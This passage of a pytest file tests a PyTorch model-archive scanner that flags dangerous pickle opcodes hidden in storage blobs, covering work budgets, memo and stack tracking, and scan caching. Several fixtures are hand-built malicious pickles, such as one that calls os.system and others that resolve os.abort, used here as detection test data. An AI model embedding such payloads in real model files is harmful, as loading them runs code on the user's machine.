    assert result.metadata["pickle_verdict"] == "malicious"
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert should_cache_scan_result(result.to_dict()) is False


def test_pytorch_zip_memo_round6_extended_liveness_is_reserved_before_copy(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    remaining = [65536]
    lengths: list[int] = []
    admitted = 0
    reservations: list[int] = []
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget
    original_live = PyTorchZipScanner._truncated_text_pickle_has_live_string_operands

    class ObservedBytes(bytes):
        def __getitem__(self, key: Any) -> Any:
            if (
                isinstance(key, slice)
                and sys._getframe(1).f_code.co_name == "_raw_nested_text_candidate_has_later_security_context"
            ):
                start, end, step = key.indices(len(self))
                if step == 1 and end - start > 8192:
                    reserved_bytes = reservations.pop(0)
                    assert reserved_bytes == end - start
            return super().__getitem__(key)

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal admitted
        assert budget is remaining
        allowed = original_consume(budget, work_bytes)
        if allowed:
            admitted += work_bytes
            if sys._getframe(1).f_code.co_name == "_raw_nested_text_candidate_has_later_security_context":
                reservations.append(work_bytes)
        return allowed

    def live(candidate: bytes, **kwargs: Any) -> bool:
        lengths.append(len(candidate))
        assert sum(lengths) <= admitted
        return original_live(candidate, **kwargs)

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    monkeypatch.setattr(PyTorchZipScanner, "_truncated_text_pickle_has_live_string_operands", staticmethod(live))
    value = ObservedBytes(b"S'a'\np0\n0" * 12 + b"N0" * 5000 + b"g0\n\x93.")
    for _ in range(8):
        # The raw/trailing callers reserve their small initial candidate.
        if not consume(remaining, 8192):
            break
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, work_budget_remaining=remaining
        )
        if remaining[0] < 0:
            break
    assert remaining == [-1]
    assert any(length > 8192 for length in lengths)
    assert sum(lengths) <= admitted <= 65536


def test_pytorch_zip_memo_round6_native_liveness_work_is_bounded(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    value = b"X\xff\xff\xff\x7f" + b"S'a'\np0\n0" * 12 + b"N0" * 50000 + b"g0\n\x93."
    lengths: list[int] = []
    visits = 0
    original_live = PyTorchZipScanner._truncated_text_pickle_has_live_string_operands
    original_genops = pickletools.genops

    def live(candidate: bytes, **kwargs: Any) -> bool:
        lengths.append(len(candidate))
        return original_live(candidate, **kwargs)

    def genops(sample: Any) -> Iterator[Any]:
        nonlocal visits
        for operation in original_genops(sample):
            visits += 1
            yield operation

    with monkeypatch.context() as patch:
        patch.setattr(PyTorchZipScanner, "_truncated_text_pickle_has_live_string_operands", staticmethod(live))
        patch.setattr(pickletools, "genops", genops)
        result = _scan_referenced_float_storage_blob(tmp_path, "memo-round6-liveness.pt", value)
    assert sum(lengths) <= 65536
    assert visits <= 8 * 65536
    assert result.success is False
    assert result.metadata["pickle_verdict"] == "clean"
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        "literal inspection work allowance exhausted" in entry["exception"]
        for check in result.checks
        for entry in check.details.get("entries", [])
    )
    assert should_cache_scan_result(result.to_dict()) is False
    _assert_pytorch_zip_inconclusive_not_cached(
        tmp_path / "memo-round6-liveness.pt",
        tmp_path / "cache-memo-round6-liveness",
        "pytorch_zip_pickle_discovery_incomplete",
        expected_success=False,
        expected_exit_code=2,
    )


@pytest.mark.parametrize("gap", [b"N0", b"\x880", b"\x890", b"]0", b")0", b"}0", b"\x8f0", b"(1"])
def test_pytorch_zip_memo_round6_inert_gap_cannot_restore_popped_strings(gap: bytes) -> None:
    prefix = b"S'os'\np0\n0S'system'\np1\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    value = prefix + gap * 33000 + b"\x93g0\nR."
    remaining = [65536]
    assert (
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, work_budget_remaining=remaining
        )
        is False
    )
    assert remaining[0] >= 0


@pytest.mark.parametrize(
    "barrier", [b"2", b"\x94", b"R", b"b", b"\x81", b"\x92", b"Q", b"o", b"l", b"!", b"S'x'\n", b"g0\n"]
)
def test_pytorch_zip_memo_round6_inert_gap_rejects_no_uncertain_barrier(barrier: bytes) -> None:
    prefix = b"S'os'\np0\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    value = prefix + b"N0" * 33000 + barrier + b"\x93g0\nR."
    remaining = [65536]
    assert (
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, work_budget_remaining=remaining
        )
        is True
    )
    assert remaining == [-1]


@pytest.mark.parametrize(
    "prefix, can_reject",
    [
        (b"S'one'\np0\n0", True),
        (b"S'one'\np0\n(", True),
        (b"S'one'\np0\nS'two'\np1\n(", False),
        (b"S'one'\np0\n0\x970", False),
        (b"S'one'\np0\n0cos\nabort\n0", False),
        (b"S'one'\np0\n0.", False),
        (b"S'one'\np0\n0!", False),
        (b"S'one'\np0\n0B\xff\xff\xff\x7f", False),
    ],
)
def test_pytorch_zip_memo_round6_inert_gap_requires_known_complete_stack(prefix: bytes, can_reject: bool) -> None:
    value = prefix + b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    observed = [False]
    PyTorchZipScanner._truncated_text_pickle_has_live_string_operands(value, can_reject_inert_gap=observed)
    assert observed == [can_reject]


@pytest.mark.parametrize("barrier", [b"2", b"g0\n", b"S'abort'\n"])
def test_pytorch_zip_memo_round6_inert_gap_keeps_later_string_sources(barrier: bytes) -> None:
    prefix = b"S'os'\np0\n"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    # The final padding NONE must not sit above the retained string.
    if prefix.endswith(b"N"):
        prefix += b"0"
    value = prefix + b"N0" * 100 + barrier + b"\x93g0\nR."
    assert PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(value, 0) is True


@pytest.mark.parametrize("mode", ["raw", "trailing", "recursive", "siblings"])
def test_pytorch_zip_memo_round6_gap_searches_share_caller_reservations(
    monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    payload = b"S'a'\np0\n0" * 12 + b"N0" * 5000 + b"\x93g0\nR."
    # Keep the length header free of unrelated EXT candidate bytes.
    payload = payload.ljust(0x3000, b"!")
    literal = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    value = payload if mode in {"raw", "trailing"} else literal * 2 if mode == "siblings" else literal
    remaining = [65536]
    original_pattern = pytorch_zip_scanner_module._RAW_NESTED_INERT_STACK_GAP_RE
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget
    candidate_reservations = 0
    searches = 0
    searched_bytes = 0
    previous_reservations = 0
    nested_depths: set[int] = set()

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal candidate_reservations
        assert budget is remaining
        allowed = original_consume(budget, work_bytes)
        caller = sys._getframe(1).f_code.co_name
        if (
            allowed
            and caller
            in {
                "_literal_value_has_raw_nested_security_pickle",
                "_trailing_candidate_has_raw_nested_security_pickle",
                "_raw_nested_binary_opcode_candidate_has_structural_signal",
            }
            and work_bytes == 8192
        ):
            candidate_reservations += 1
        return allowed

    class CountedGap:
        def search(self, source: bytes, start: int, end: int) -> Any:
            nonlocal searches, searched_bytes, previous_reservations
            assert candidate_reservations > previous_reservations
            previous_reservations = candidate_reservations
            frame: Any = sys._getframe(1)
            while frame is not None:
                if frame.f_code.co_name == "_literal_value_has_raw_nested_security_pickle":
                    nested_depths.add(frame.f_locals["nested_literal_depth"])
                frame = frame.f_back
            match = original_pattern.search(source, start, end)
            searches += 1
            searched_bytes += (end if match is None else match.end()) - start
            return match

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    monkeypatch.setattr(pytorch_zip_scanner_module, "_RAW_NESTED_INERT_STACK_GAP_RE", CountedGap())
    if mode == "trailing":
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    else:
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining)
    assert 1 < searches <= candidate_reservations <= 8
    assert 0 < searched_bytes <= 8 * 4 * 65536
    if mode in {"recursive", "siblings"}:
        assert 1 in nested_depths


@pytest.mark.parametrize("mode", ["raw", "trailing"])
def test_pytorch_zip_memo_round6_rejected_gap_keeps_later_independent_danger(mode: str) -> None:
    prefix = b"S'os'\np0\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    value = prefix + b"N0" * 100 + b"\x93g0\nR.!cos\nabort\n)R."
    if mode == "raw":
        found = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    else:
        found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    assert found is True


def test_pytorch_zip_memo_round6_liveness_exhaustion_keeps_malicious_precedence(tmp_path: Path) -> None:
    value = b"X\xff\xff\xff\x7f" + b"S'a'\np0\n0" * 12 + b"N0" * 50000 + b"g0\n\x93."
    name = "memo-round6-malicious-and-liveness.pt"
    _scan_referenced_float_storage_blob(tmp_path, name, value)
    path = tmp_path / name
    with zipfile.ZipFile(path, "a") as archive:
        archive.writestr("archive/extra.pkl", b"cos\nsystem\n(S'example'\ntR.")
    result = PyTorchZipScanner().scan(str(path))
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_verdict"] == "malicious"
    assert should_cache_scan_result(result.to_dict()) is False
    assert determine_exit_code(scan_model_directory_or_file(str(path), cache_enabled=False)) == 1


@pytest.mark.parametrize("security_signal", [False, True], ids=["benign-control", "overlapping-wrapper"])
def test_pytorch_zip_context_round6_deeper_wrapper_preserves_independent_stop(
    tmp_path: Path, security_signal: bool
) -> None:
    body = b"\x80\x04\x8c\x02os\x8c\x05abortC\x01"
    inner = b"\x80\x04C" + bytes([len(body)]) + body
    continuation = b".0\x93)R." if security_signal else b".000N."
    value = b"C" + bytes([len(inner)]) + inner + continuation
    if security_signal:
        assert value.hex() == "43138004430f80048c026f738c0561626f727443012e309329522e"
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    result = _scan_referenced_float_storage_blob(tmp_path, "round6-deeper-wrapper.pt", b"N.!" + value)
    if security_signal:
        assert result.success is False
        assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
        assert "archive/data/0" in result.metadata["pickle_files"]
        assert should_cache_scan_result(result.to_dict()) is False
    else:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert should_cache_scan_result(result.to_dict()) is True


@pytest.mark.parametrize(
    ("security_code", "security_name"),
    [
        (b"\x82", "EXT1"),
        (b"\x83", "EXT2"),
        (b"\x84", "EXT4"),
        (b"c", "GLOBAL"),
        (b"\x93", "STACK_GLOBAL"),
        (b"R", "REDUCE"),
        (b"b", "BUILD"),
        (b"i", "INST"),
        (b"o", "OBJ"),
        (b"\x81", "NEWOBJ"),
        (b"\x92", "NEWOBJ_EX"),
        (b"P", "PERSID"),
        (b"Q", "BINPERSID"),
    ],
)
def test_pytorch_zip_context_round6_absence_proof_keeps_every_security_class(
    security_code: bytes, security_name: str
) -> None:
    assert security_name in pytorch_zip_scanner_module._PICKLE_SECURITY_RELEVANT_OPCODES
    value = b"C\x03U\x01!" + security_code + b"!"
    is_prefix = [False]
    assert PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        5,
        payload_is_prefix=is_prefix,
        work_budget_remaining=[65536],
    ) == (2, len(value))
    assert is_prefix == [False]


@pytest.mark.parametrize("boundary", ["complete", "prefix", "continuation-cap"])
def test_pytorch_zip_context_round6_absence_proof_requires_complete_bounded_range(boundary: str) -> None:
    cap = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    value = b"C\x03U\x01!" + b"!" * (cap + 1 if boundary == "continuation-cap" else 8)
    is_prefix = [False]
    bounds = PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        5,
        sample_is_prefix=boundary == "prefix",
        payload_is_prefix=is_prefix,
        work_budget_remaining=[65536],
    )
    assert bounds == (2, 5 if boundary == "complete" else min(len(value), 5 + cap))
    assert is_prefix == [boundary != "complete"]


def test_pytorch_zip_context_round6_absence_proof_is_precharged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value = b"C\x03U\x01!" + b"!" * 8
    remaining = [len(value) - 2 - 1]

    def unexpected_compile(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("The complete-range absence proof must be reserved before inspection")

    monkeypatch.setattr(pytorch_zip_scanner_module.re, "compile", unexpected_compile)
    assert PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        5,
        work_budget_remaining=remaining,
    ) == (2, 5)
    assert remaining == [-1]


@pytest.mark.parametrize(
    "operand",
    [
        pytest.param(b"S'c'\n", id="string"),
        pytest.param(b"Vc\n", id="unicode"),
        pytest.param(b"T\x01\x00\x00\x00c", id="binstring"),
        pytest.param(b"U\x01c", id="short-binstring"),
        pytest.param(b"X\x01\x00\x00\x00c", id="binunicode"),
        pytest.param(b"\x8c\x01c", id="short-binunicode"),
        pytest.param(b"\x8d\x01\x00\x00\x00\x00\x00\x00\x00c", id="binunicode8"),
        pytest.param(b"B\x01\x00\x00\x00c", id="binbytes"),
        pytest.param(b"C\x01c", id="short-binbytes"),
        pytest.param(b"\x8e\x01\x00\x00\x00\x00\x00\x00\x00c", id="binbytes8"),
        pytest.param(b"\x96\x01\x00\x00\x00\x00\x00\x00\x00c", id="bytearray8"),
        pytest.param(b"\x8a\x01c", id="long1"),
        pytest.param(b"\x8b\x01\x00\x00\x00c", id="long4"),
        pytest.param(b"Jc\x00\x00\x00", id="binint"),
        pytest.param(b"Kc", id="binint1"),
        pytest.param(b"Mc\x00", id="binint2"),
        pytest.param(b"Gc\x00\x00\x00\x00\x00\x00\x00", id="binfloat"),
        pytest.param(b"Nqc", id="binput"),
        pytest.param(b"Nrc\x00\x00\x00", id="long-binput"),
        pytest.param(b"hc", id="binget"),
        pytest.param(b"jc\x00\x00\x00", id="long-binget"),
        pytest.param(b"\x80c", id="proto"),
        pytest.param(b"\x95c\x00\x00\x00\x00\x00\x00\x00", id="frame"),
    ],
)
@pytest.mark.parametrize("candidate_start", [False, True], ids=["inert-operand", "possible-independent-start"])
def test_pytorch_zip_context_round6_stop_retains_operand_overlap(operand: bytes, candidate_start: bool) -> None:
    if not candidate_start:
        operand = operand.replace(b"c", b"!")
    body = b"\x80\x04" + operand
    value = b"C" + bytes([len(body)]) + body + b".later"
    literal_end = 2 + len(body)
    is_prefix = [True]
    bounds = PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        literal_end,
        sample_is_prefix=True,
        payload_is_prefix=is_prefix,
        work_budget_remaining=[65536],
    )
    assert bounds == (2, len(value) if candidate_start else literal_end + 1)
    assert is_prefix == [candidate_start]


def test_pytorch_zip_context_round6_operand_overlap_inspection_is_precharged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value = b"C\x05\x80\x04C\x01c.later"
    literal_end = 7
    remaining = [len(value) - literal_end + len(value) - 2]
    original_compile = pytorch_zip_scanner_module.re.compile

    class UnsearchedPattern:
        def search(self, *args: Any, **kwargs: Any) -> Any:
            raise AssertionError("Operand bytes must be reserved before inspection")

    def counted_compile(*args: Any, **kwargs: Any) -> Any:
        original_compile(*args, **kwargs)
        return UnsearchedPattern()

    monkeypatch.setattr(pytorch_zip_scanner_module.re, "compile", counted_compile)
    assert PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
        value,
        2,
        literal_end,
        sample_is_prefix=True,
        work_budget_remaining=remaining,
    ) == (2, literal_end)
    assert remaining == [-1]


@pytest.mark.parametrize("payload_size, short_positive", [(1000, False), (6000, False), (6000, True)])
def test_pytorch_zip_complete_round6_headerless_fallback_requires_distinct_sample(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, payload_size: int, short_positive: bool
) -> None:
    payload = b"!" * payload_size
    value = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    binary_calls: list[tuple[int, bool]] = []
    extension_calls: list[int] = []

    def binary(
        candidate: bytes,
        *,
        candidate_is_prefix: bool,
        nested_literal_depth: int = 0,
        work_budget_remaining: list[int] | None = None,
    ) -> bool:
        binary_calls.append((len(candidate), candidate_is_prefix))
        return short_positive and candidate_is_prefix

    def extension(candidate: bytes, *, work_budget_remaining: list[int] | None = None) -> bool:
        extension_calls.append(len(candidate))
        return False

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_binary_candidate_should_scan", staticmethod(binary))
    monkeypatch.setattr(
        PyTorchZipScanner,
        "_headerless_extension_candidate_should_scan_trusted_storage_sample",
        staticmethod(extension),
    )
    model_path = tmp_path / "distinct-headerless.pt"
    with zipfile.ZipFile(model_path, "w") as archive:
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/data/0", value)
    scanner = PyTorchZipScanner()
    with zipfile.ZipFile(model_path) as archive:
        result = scanner._trusted_storage_entry_looks_like_pickle_with_work_budget(
            archive,
            archive.getinfo("archive/data/0"),
            ScanResult(scanner_name=scanner.name),
            max_probe_bytes=65536,
        )
    short_size = pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES
    expected = [(len(value), False)]
    if len(value) > short_size:
        expected.append((short_size, True))
    assert binary_calls == expected
    assert result is short_positive
    assert extension_calls == ([] if short_positive else [length for length, _ in expected])


@pytest.mark.parametrize(
    "prefix, terminal",
    [
        (b"S'name'\np1\n0g0\n", True),
        (b"S'x'\n0.", True),
        (b"S'x'\n00", True),
        (b"S'x'\n0!", True),
        (b"S'x'\n0cos\nabort\n0g9\n", False),
        (b"S'x'\n0\x970g9\n", False),
        (b"S'x'\np0\n0X\xa0\x86\x01\x00", False),
    ],
)
def test_pytorch_zip_memo_round6_terminal_prefix_requires_identical_fresh_context(
    prefix: bytes, terminal: bool
) -> None:
    value = prefix + b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    observed = [False]
    PyTorchZipScanner._truncated_text_pickle_has_live_string_operands(value, prefix_is_terminal=observed)
    assert observed == [terminal]


@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_memo_round6_truncated_string_is_completed_by_extension(sample_is_prefix: bool) -> None:
    name = b"a" * 8200
    value = b"S'os'\np0\nX" + len(name).to_bytes(4, "little") + name + b"\x93g0\nR."
    remaining = [65536]
    assert (
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
        is True
    )
    assert remaining[0] >= 0


@pytest.mark.parametrize("prefix", [b"", b"X\xff\xff\xff\x7f"], ids=["reported-core", "impossible-header"])
def test_pytorch_zip_public_round6_unquoted_string_recovery_has_linear_work(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, prefix: bytes
) -> None:
    storage_blob = prefix + b"c!" * 65 + b"S" * 65536
    work_limit = 2 * len(storage_blob)
    span_probes = 0
    span_range_bytes = 0
    original_span = PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at
    original_ranges = PyTorchZipScanner._raw_nested_pickle_literal_spans_in_range

    def counted_span(value: bytes, literal_opcode_start: int, **kwargs: Any) -> tuple[int, int, int] | None:
        nonlocal span_probes
        span_probes += 1
        assert span_probes <= work_limit, "malformed STRING starts repeatedly reconstruct their growing prefix"
        return original_span(value, literal_opcode_start, **kwargs)

    def counted_ranges(
        value: bytes, search_start: int, search_end: int, **kwargs: Any
    ) -> Iterator[tuple[int, int, int]]:
        nonlocal span_range_bytes
        span_range_bytes += search_end - search_start
        assert span_range_bytes <= work_limit, "ownership recovery must remain linear across fallback windows"
        yield from original_ranges(value, search_start, search_end, **kwargs)

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_span_starting_at", staticmethod(counted_span))
    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_pickle_literal_spans_in_range", staticmethod(counted_ranges))
    model_path = tmp_path / "dense_unquoted_string_storage.pt"
    storage_blob += b" " * (-len(storage_blob) % 4)
    with zipfile.ZipFile(model_path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/byteorder", "little")
        archive.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", storage_blob))
        archive.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))
    assert result.success
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"
    assert should_cache_scan_result(result.to_dict())


@pytest.mark.parametrize("operand_state", ["popped", "overwritten"])
def test_pytorch_zip_memo_round6_delayed_retries_share_work_across_string_starts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, operand_state: str
) -> None:
    payload = _context_memo_pickle("text", pop_operands=operand_state == "popped")
    overwrite = b"Np0\n0Np1\n0" if operand_state == "overwritten" else b""
    payload = payload.replace(b"g0\ng1\n", b"N0" * 5000 + overwrite + b"g0\ng1\n", 1)
    admitted = 0
    parsed = 0
    reservations = 0
    previous_reservations = 0
    searches = 0
    searched = 0
    starts: set[int] = set()
    previous_ends: dict[int, int] = {}
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget
    original_live = PyTorchZipScanner._truncated_text_pickle_has_live_string_operands
    original_gap = pytorch_zip_scanner_module._RAW_NESTED_INERT_STACK_GAP_RE

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal admitted, reservations
        allowed = original_consume(budget, work_bytes)
        if allowed:
            admitted += work_bytes
            if work_bytes >= 8192 and sys._getframe(1).f_code.co_name in {
                "_literal_value_has_raw_nested_security_pickle",
                "_trailing_candidate_has_raw_nested_security_pickle",
                "_raw_nested_binary_opcode_candidate_has_structural_signal",
                "_raw_nested_text_candidate_has_later_security_context",
            }:
                reservations += 1
        return allowed

    def live(candidate: bytes, **kwargs: Any) -> bool:
        nonlocal parsed
        parsed += len(candidate)
        caller = sys._getframe(1)
        starts.add(caller.f_locals["offset"])
        assert parsed <= admitted <= 65536
        return original_live(candidate, **kwargs)

    class CountedGap:
        def search(self, source: bytes, start: int, end: int) -> Any:
            nonlocal searches, searched, previous_reservations
            caller = sys._getframe(1)
            offset = caller.f_locals["offset"]
            assert reservations > previous_reservations
            previous_reservations = reservations
            assert start > previous_ends.get(offset, offset)
            previous_ends[offset] = start
            assert caller.f_locals["can_reject_inert_gap"] == [True]
            match = original_gap.search(source, start, end)
            searches += 1
            searched += (end if match is None else match.end()) - start
            return match

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    monkeypatch.setattr(PyTorchZipScanner, "_truncated_text_pickle_has_live_string_operands", staticmethod(live))
    monkeypatch.setattr(pytorch_zip_scanner_module, "_RAW_NESTED_INERT_STACK_GAP_RE", CountedGap())
    result = _scan_referenced_float_storage_blob(
        tmp_path, "memo-round6-delayed-retries.pt", b"X\xff\xff\xff\x7f" + payload
    )
    assert result.success is True
    assert result.metadata["pickle_verdict"] == "clean"
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert should_cache_scan_result(result.to_dict()) is True
    assert len(starts) == 3
    assert 3 < searches <= reservations <= 8
    assert searched <= 8 * 4 * 65536
    assert parsed <= admitted <= 65536


@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_memo_round6_retry_inside_operand_keeps_marker_ownership(
    monkeypatch: pytest.MonkeyPatch, security_signal: bool
) -> None:
    prefix = b"S'os'\np0\n0S'abort'\np1\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    operand = b"a" * 40 + b"\xc2\x93" + b"a" * 30
    tail = b"g0\ng1\n" + (b"" if security_signal else b"00") + b"\x93)R."
    value = prefix + b"N0" * 100 + b"X" + len(operand).to_bytes(4, "little") + operand + b"0" + tail
    searches = 0
    original_gap = pytorch_zip_scanner_module._RAW_NESTED_INERT_STACK_GAP_RE

    class CountedGap:
        def search(self, source: bytes, start: int, end: int) -> Any:
            nonlocal searches
            searches += 1
            assert start == 8192
            return original_gap.search(source, start, end)

    monkeypatch.setattr(pytorch_zip_scanner_module, "_RAW_NESTED_INERT_STACK_GAP_RE", CountedGap())
    remaining = [65536]
    assert PyTorchZipScanner._consume_raw_nested_pickle_work_budget(remaining, 8192)
    assert (
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, work_budget_remaining=remaining
        )
        is security_signal
    )
    assert searches == 1
    assert remaining[0] >= 0


@pytest.mark.parametrize("barrier_count", [2, 12])
def test_pytorch_zip_memo_round6_retry_progress_and_exhaustion(
    monkeypatch: pytest.MonkeyPatch, barrier_count: int
) -> None:
    prefix = b"S'os'\np0\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    value = prefix + (b"N0" * 100 + b"g0\n0") * barrier_count + b"N0" * 33000 + b"\x93g0\nR."
    remaining = [65536]
    admitted = 0
    reservations: list[int] = []
    copied: list[int] = []
    searched = 0
    searches = 0
    previous_end = 0
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget
    original_gap = pytorch_zip_scanner_module._RAW_NESTED_INERT_STACK_GAP_RE

    class ObservedBytes(bytes):
        def __getitem__(self, key: Any) -> Any:
            if isinstance(key, slice) and sys._getframe(1).f_code.co_name == (
                "_raw_nested_text_candidate_has_later_security_context"
            ):
                start, end, step = key.indices(len(self))
                if step == 1 and end - start >= 8192:
                    reserved_bytes = reservations.pop(0)
                    assert reserved_bytes == end - start
                    assert not copied or end - start > copied[-1]
                    copied.append(end - start)
            return super().__getitem__(key)

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal admitted
        assert budget is remaining
        allowed = original_consume(budget, work_bytes)
        if allowed:
            admitted += work_bytes
            if work_bytes >= 8192:
                reservations.append(work_bytes)
        return allowed

    class CountedGap:
        def search(self, source: bytes, start: int, end: int) -> Any:
            nonlocal searches, searched, previous_end
            assert len(copied) == searches + 1
            assert start > previous_end
            previous_end = start
            assert sys._getframe(1).f_locals["can_reject_inert_gap"] == [True]
            match = original_gap.search(source, start, end)
            searches += 1
            searched += (end if match is None else match.end()) - start
            return match

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    monkeypatch.setattr(pytorch_zip_scanner_module, "_RAW_NESTED_INERT_STACK_GAP_RE", CountedGap())
    assert consume(remaining, 8192)
    result = PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
        ObservedBytes(value), 0, work_budget_remaining=remaining
    )
    assert result is (barrier_count == 12)
    assert (remaining == [-1]) is (barrier_count == 12)
    assert len(copied) == searches <= 8
    assert sum(copied) <= admitted <= 65536
    assert searched <= 8 * 4 * 65536


@pytest.mark.parametrize("mode", ["raw", "trailing"])
def test_pytorch_zip_memo_round6_retry_rejection_keeps_later_independent_danger(mode: str) -> None:
    prefix = b"S'os'\np0\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    value = prefix + b"N0" * 100 + b"g0\n0" + b"N0" * 100 + b"\x93.!cos\nabort\n)R."
    if mode == "raw":
        found = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    else:
        found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    assert found is True


@pytest.mark.parametrize("eligible", [False, True])
def test_pytorch_zip_memo_round6_unaffordable_retry_preserves_memo_admission(eligible: bool) -> None:
    prefix = b"S'os'\np0\n0"
    prefix += b"N0" * ((8192 - len(prefix)) // 2) + b"N" * ((8192 - len(prefix)) % 2)
    value = prefix + b"N0" * 100 + (b"g0\n" if eligible else b"g9\n") + b"N0" * 1000 + b"\x93."
    remaining = [9000]
    assert PyTorchZipScanner._consume_raw_nested_pickle_work_budget(remaining, 8192)
    assert (
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, work_budget_remaining=remaining
        )
        is eligible
    )
    if eligible:
        assert remaining == [-1]
    else:
        assert remaining[0] > 0


@pytest.mark.parametrize("earlier", [b"\x97", b"cos\nabort\n0"], ids=["unknown-buffer", "known-security"])
def test_pytorch_zip_memo_round6_retry_keeps_unknown_and_security_context(earlier: bytes) -> None:
    value = b"S'os'\np0\n0" + earlier + b"N0" * 4200 + b"g0\nS'abort'\n\x93)R."
    remaining = [65536]
    assert PyTorchZipScanner._consume_raw_nested_pickle_work_budget(remaining, 8192)
    assert (
        PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(
            value, 0, work_budget_remaining=remaining
        )
        is True
    )
    assert remaining[0] >= 0


def test_pytorch_zip_memo_round6_retry_keeps_enclosing_memo_recovery() -> None:
    value = b"S'os'\np0\n0" + b"N0" * 5000
    name_offset = len(value)
    value += b"S'abort'\np1\n0" + b"N0" * 5000 + b"g0\ng1\n\x93)R."
    remaining = [65536]
